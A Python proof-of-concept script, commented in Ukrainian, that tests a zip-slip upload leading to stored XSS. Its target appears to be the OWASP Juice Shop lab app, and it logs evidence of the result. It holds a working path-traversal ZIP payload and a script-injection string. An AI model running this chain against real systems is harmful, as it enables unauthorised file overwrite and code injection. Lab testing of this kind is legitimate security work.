#!/usr/bin/env python3
# Перевірка ланцюжка: zip-slip у POST /file-upload -> підміна файлу субтитрів -> GET /promotion (XSS).
# Лише для ізольованого стенда labnet. Маркер безпечний: alert('RGR-XSS').
# Використання: python3 zipslip.py <каталог_результатів>
import http.client, io, json, os, sys, time, zipfile, datetime
import urllib.parse
BASE = os.environ.get('TARGET', 'http://target:3000')
OUT = sys.argv[1]; os.makedirs(OUT, exist_ok=True)
U = urllib.parse.urlsplit(BASE)
SUBS = "WEBVTT\n\n00:00.000 --> 00:02.000\n</script><script>alert('RGR-XSS')</script>\n"
ENTRY = '../../frontend/dist/frontend/assets/public/videos/owasp_promo.vtt'

def send(method, path, body=b'', headers=None):
    c = http.client.HTTPConnection(U.hostname, U.port, timeout=60)
    h = {'User-Agent': 'rgr-lab-tester'}; h.update(headers or {})
    c.request(method, path, body=body, headers=h); r = c.getresponse(); raw = r.read(); c.close()
    return {'method': method, 'path': path, 'req_headers': h, 'req_body': body,
            'status': r.status, 'reason': r.reason, 'resp_headers': r.getheaders(), 'resp_body': raw}

def dump(name, title, exs, note):
    L = [f'=== {title} ===', f'Час (UTC): {datetime.datetime.now(datetime.timezone.utc).strftime("%Y-%m-%dT%H:%M:%S")}Z',
         f'Цільовий стенд: {BASE}', f'Пояснення: {note}', '']
    for i, x in enumerate(exs, 1):
        L.append(f'--- Пара {i}: {x["method"]} {x["path"]}')
        L.append(f'>>> REQUEST {x["method"]} {x["path"]} HTTP/1.1')
        for k, v in x['req_headers'].items(): L.append(f'{k}: {v}')
        if x['req_body'] and x['method'] == 'POST' and x['path'] == '/file-upload':
            L.append(f'(тіло: multipart, ZIP з записом "{ENTRY}", вміст субтитрів {len(SUBS)} байт)')
        L.append(''); L.append(f'<<< RESPONSE HTTP/1.1 {x["status"]} {x["reason"]}')
        for k, v in x['resp_headers']: L.append(f'{k}: {v}')
        L.append(''); b = x['resp_body'].decode('utf-8', 'replace')
        L.append(b[:1500] + (' …[обрізано]' if len(b) > 1500 else '')); L.append('')
    open(os.path.join(OUT, name + '.txt'), 'w', encoding='utf-8').write('\n'.join(L))

buf = io.BytesIO()
with zipfile.ZipFile(buf, 'w') as z:
    z.writestr(ENTRY, SUBS)
boundary = 'RGRBOUNDARY7MA4YWxkTrZu0gW'
body = (f'--{boundary}\r\nContent-Disposition: form-data; name="file"; filename="rgr.zip"\r\n'
        f'Content-Type: application/zip\r\n\r\n').encode() + buf.getvalue() + f'\r\n--{boundary}--\r\n'.encode()
up = send('POST', '/file-upload', body, {'Content-Type': f'multipart/form-data; boundary={boundary}'})
get0 = send('GET', '/promotion')
marker_before = b"alert('RGR-XSS')" in get0['resp_body']
dump('zipslip-upload', 'Zip-slip: POST /file-upload з ZIP-записом до каталогу frontend/dist', [up], 'Запит завантаження; статус 2xx означає, що файл прийнято (розпакування може бути вимкнено).')
dump('promotion-after-upload', 'GET /promotion після завантаження', [get0], 'Маркер у HTML сторінки означає, що вміст субтитрів вставлено без екранування.')
verdict = {'upload_status': up['status'], 'marker_in_promotion': marker_before}
json.dump(verdict, open(os.path.join(OUT, 'verdict.json'), 'w'), indent=2)
print(json.dumps(verdict))
